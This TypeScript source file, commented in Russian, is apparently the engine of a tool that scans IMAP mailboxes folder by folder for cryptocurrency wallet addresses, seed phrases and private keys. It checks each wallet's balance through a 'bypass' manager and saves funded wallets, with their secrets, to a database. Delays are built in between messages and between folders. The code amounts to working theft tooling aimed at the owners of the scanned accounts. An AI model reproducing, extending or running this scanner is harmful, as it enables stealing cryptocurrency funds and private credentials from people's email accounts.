// scanner-engine.ts - Основной движок сканирования

import { ImapFlow } from 'imapflow';
import { parseEmail, ParsedResult } from './parser';
import { checkBalance } from './balance-checker';
import { saveWallet, getWalletExists } from './database';
import { config } from './config';
import { BypassManager } from './bypass';

export async function scanMailbox(
    client: ImapFlow,
    accountEmail: string,
    bypassManager?: BypassManager,
    onProgress?: (current: number, total: number) => void
): Promise<number> {
    let foundCount = 0;
    let emailsScanned = 0;
    
    const folders = await client.list();
    
    for (const folder of folders) {
        // Пропускаем исключённые папки
        if (config.excludeFolders.some(ex => folder.path.toLowerCase().includes(ex.toLowerCase()))) {
            continue;
        }
        
        console.log(`📁 Сканируем папку: ${folder.path}`);
        
        await client.mailboxOpen(folder.path);
        
        // Получаем UID писем
        const messages = await client.search({ uid: '1:*' });
        const uids = messages.slice(-config.maxEmailsToScan);
        
        if (onProgress) {
            onProgress(0, uids.length);
        }
        
        let processed = 0;
        for (const uid of uids) {
            try {
                // Задержка между письмами
                await delay(config.delayBetweenEmailsMs);
                
                const fullMsg = await client.fetchOne(uid, { source: true });
                if (fullMsg?.source) {
                    const parsed: ParsedResult = await parseEmail(fullMsg.source);
                    
                    // Проверяем найденные адреса
                    for (const { currency, address } of parsed.addresses) {
                        // Проверяем, не найден ли уже этот кошелёк
                        const exists = await getWalletExists(address);
                        if (!exists) {
                            const balance = await checkBalance(address, currency, bypassManager);
                            if (balance && balance.usdValue >= config.minBalanceUsd) {
                                await saveWallet({
                                    address,
                                    currency: balance.currency,
                                    balance: balance.balance,
                                    usdValue: balance.usdValue,
                                    seed: parsed.seedPhrase || undefined,
                                    privateKey: parsed.privateKey || undefined,
                                    sourceFolder: folder.path,
                                    foundAt: new Date()
                                });
                                foundCount++;
                                console.log(`💰 Найден кошелёк! ${balance.currency}: ${address} ($${balance.usdValue.toFixed(2)})`);
                            }
                        }
                    }
                    
                    emailsScanned++;
                }
                
                processed++;
                if (onProgress) {
                    onProgress(processed, uids.length);
                }
                
            } catch (err) {
                console.error(`Ошибка обработки письма ${uid}:`, err);
            }
        }
        
        // Задержка между папками
        await delay(config.delayBetweenFoldersMs);
    }
    
    return foundCount;
}

function delay(ms: number): Promise<void> {
    return new Promise(resolve => setTimeout(resolve, ms));
}